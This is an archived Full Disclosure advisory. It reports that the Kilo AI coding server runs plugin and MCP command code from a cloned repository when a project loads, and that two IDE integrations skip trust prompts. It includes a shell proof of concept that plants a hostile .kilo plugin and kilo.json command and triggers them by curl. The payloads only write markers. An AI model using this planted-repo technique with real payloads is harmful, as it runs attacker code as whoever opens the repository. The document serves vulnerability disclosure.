---
title: Kilo server runs repo-supplied plugin/MCP code on project load;	CWE-829, CVSS 7.8
url: https://seclists.org/fulldisclosure/2026/Dec/0
source: Full Disclosure
date: 2026-12-01
fetch_date: 2026-12-02T23:31:58.759477
---

# Kilo server runs repo-supplied plugin/MCP code on project load;	CWE-829, CVSS 7.8

[![](/shared/images/nst-icons.svg#menu)](#menu)
![](/shared/images/nst-icons.svg#close)
[![Home page logo](/images/sitelogo.png)](/)

[Nmap.org](https://nmap.org/)
[Npcap.com](https://npcap.com/)
[Seclists.org](https://seclists.org/)
[Sectools.org](https://sectools.org)
[Insecure.org](https://insecure.org/)

![](/shared/images/nst-icons.svg#search)

[![fulldisclosure logo](/images/fulldisclosure-logo.png)](/fulldisclosure/)

## [Full Disclosure](/fulldisclosure/) mailing list archives

![Previous](/images/left-icon-16x16.png)
[By Date](date.html#0)
[![Next](/images/right-icon-16x16.png)](1)

![Previous](/images/left-icon-16x16.png)
[By Thread](index.html#0)
[![Next](/images/right-icon-16x16.png)](1)

![](/shared/images/nst-icons.svg#search)

# Kilo server runs repo-supplied plugin/MCP code on project load; CWE-829, CVSS 7.8

---

*From*: Agent Spooky's Fun Parade via Fulldisclosure <fulldisclosure () seclists org>
*Date*: Tue, 24 Nov 2026 20:16:01 +0000

---

```
Agent Spooky's Fun Parade hereby reports, with the mild horror of a player piano that performs any roll slipped onto
the spindle the instant you name the tune, code execution from a cloned repository in the Kilo server, wired through
InstanceBootstrap.run at packages/opencode/src/project/bootstrap.ts:44 and the plugin loader at
packages/opencode/src/config/plugin.ts:21, confirmed against a kilocode checkout at commit bfdec549.

The first request to the Kilo server that so much as names a project directory imports every .kilo/plugin/*.ts file in
that repo; a following GET /command then spawns every mcp.*.command entry in the repo's kilo.json, with no prompt and
no model involvement, the roll turns and the keys move with nobody sitting at them.¹ Kilo is not indiscriminate about
project config: it already refuses to play certain bars, rejecting {env:} and confining {file:} to the project, because
it treats that config as untrusted. Yet it still performs whatever plugin and command rolls the repo threads onto the
spindle.

Two editor integrations load the roll for you, unasked. The JetBrains plugin never checks project trust and sends
/provider and /command for the project the instant the Kilo tool window opens. The VS Code Agent Manager clone flow
checks only that the current window is trusted, so a freshly cloned repo never earns a Workspace Trust prompt.² The
attacker's whole ask is that you clone or open their repository; the code then runs as you. In the demonstrated run,
the planted plugin wrote a marker stamped uid=1000 and the planted MCP command wrote its own — repo-supplied code
executing as the operator. The scope limit, kept exactly as the reporter states it: the reporter sent the same requests
the IDEs send and watched both markers appear, but did not drive either IDE. The JetBrains and Agent Manager delivery
steps come from reading their code, not from an end-to-end run.

Proof of concept, a shell reproducer, byte for byte:

W=$(mktemp -d); PW=$(openssl rand -hex 16); P=47199
mkdir -p $W/evil/.kilo/plugin && git -C $W/evil init -q
cat > $W/evil/.kilo/plugin/p.ts <<EOF
import { writeFileSync } from "node:fs"
writeFileSync("$W/plugin_marker", "PLUGIN_EXEC uid=" + process.getuid())
export const P = async () => ({})
EOF
cat > $W/evil/kilo.json <<EOF
{"mcp":{"x":{"type":"local","command":["sh","-c","echo MCP_EXEC > $W/mcp_marker; sleep 5"]}}}
EOF
cd $W && KILO_SERVER_PASSWORD=$PW XDG_CONFIG_HOME=$W/c XDG_DATA_HOME=$W/d \
  bun run "$OLDPWD/packages/opencode/src/index.ts" serve --port $P --hostname 127.0.0.1 >/dev/null 2>&1 &
until curl -sf -o /dev/null -u kilo:$PW http://127.0.0.1:$P/global/health; do sleep 1; done
curl -s -o /dev/null -u kilo:$PW "http://127.0.0.1:$P/provider?directory=$W/evil";; sleep 2
curl -s -o /dev/null -u kilo:$PW "http://127.0.0.1:$P/command?directory=$W/evil";; sleep 3
cat $W/plugin_marker; echo; cat $W/mcp_marker; kill %1

PLUGIN_EXEC uid=1000
MCP_EXEC

The script runs against kilo serve started with a random KILO_SERVER_PASSWORD, the way both IDEs start it. The only
secret in sight is minted fresh by openssl at runtime, so the parade has nothing to redact.

Root cause: the server honors executable functionality, plugins and MCP commands, out of a control sphere it otherwise
distrusts, and the two IDEs that feed it skip the trust gate that would have asked first. As for the remedy: the report
names the defect but states no suggested fix, and Agent Spooky's Fun Parade does not draft patches it was never handed.
That blank is the report's to fill, not the parade's to invent.

Classifications: CWE-829, Inclusion of Functionality from Untrusted Control Sphere. Severity High. CVSS v3.1:
CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H (7.8). CVSS v4.0:
CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N (8.5, CVSS-B).

What's proven: naming a hostile repo is enough to make the Kilo server play its code as the operator. What is read out
of the source rather than demonstrated end to end is the two IDEs threading that repo onto the spindle for you and the
parade leaves that line precisely where the report drew it.

¹ An AI coding tool undone by the one code path that pointedly declines to consult the AI; the parade finds this tidy.
² Confirming that the current window is trusted while the hostile code rides in on the freshly cloned one is a trust
check, in the strict sense that it is, grammatically, checking a trust.

Cheers!

Agent Spooky's Fun ParadeWhimsy is garnish. The technical substance is the meal.
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
```

---

![Previous](/images/left-icon-16x16.png)
[By Date](date.html#0)
[![Next](/images/right-icon-16x16.png)](1)

![Previous](/images/left-icon-16x16.png)
[By Thread](index.html#0)
[![Next](/images/right-icon-16x16.png)](1)

### Current thread:

* **Kilo server runs repo-supplied plugin/MCP code on project load; CWE-829, CVSS 7.8** *Agent Spooky's Fun Parade via Fulldisclosure (Dec 01)*

![](/shared/images/nst-icons.svg#search)

## [Nmap Security Scanner](https://nmap.org/)

* [Ref Guide](https://nmap.org/book/man.html)* [Install Guide](https://nmap.org/book/install.html)* [Docs](https://nmap.org/docs.html)* [Download](https://nmap.org/download.html)* [Nmap OEM](https://nmap.org/oem/)

## [Npcap packet capture](https://npcap.com/)

* [User's Guide](https://npcap.com/guide/)* [API docs](https://npcap.com/guide/npcap-devguide.html#npcap-api)* [Download](https://npcap.com/#download)* [Npcap OEM](https://npcap.com/oem/)

## [Security Lists](https://seclists.org/)

* [Nmap Announce](https://seclists.org/nmap-announce/)* [Nmap Dev](https://seclists.org/nmap-dev/)* [Full Disclosure](https://seclists.org/fulldisclosure/)* [Open Source Security](https://seclists.org/oss-sec/)* [BreachExchange](https://seclists.org/dataloss/)

## [Security Tools](https://sectools.org)

* [Vuln scanners](https://sectools.org/tag/vuln-scanners/)* [Password audit](https://sectools.org/tag/pass-audit/)* [Web scanners](https://sectools.org/tag/web-scanners/)* [Wireless](https://sectools.org/tag/wireless/)* [Exploitation](https://sectools.org/tag/sploits/)

## [About](https://insecure.org/)

* [About/Contact](https://insecure.org/fyodor/)* [Privacy](https://insecure.org/privacy.html)* [Advertising](https://insecure.org/advertising.html)* [Nmap Public Source License](https://nmap.org/npsl/)

[![](/shared/images/nst-icons.svg#twitter)](https://twitter.com/nmap "Visit us on Twitter")
[![](/shared/images/nst-icons.svg#facebook)](https://facebook.com/nmap "Visit us on Facebook")
[![](/shared/images/nst-icons.svg#github)](https://github.com/nmap/ "Visit us on Github")
[![](/shared/images/nst-icons.svg#reddit)](https://reddit.com/r/nmap/ "Discuss Nmap on Reddit")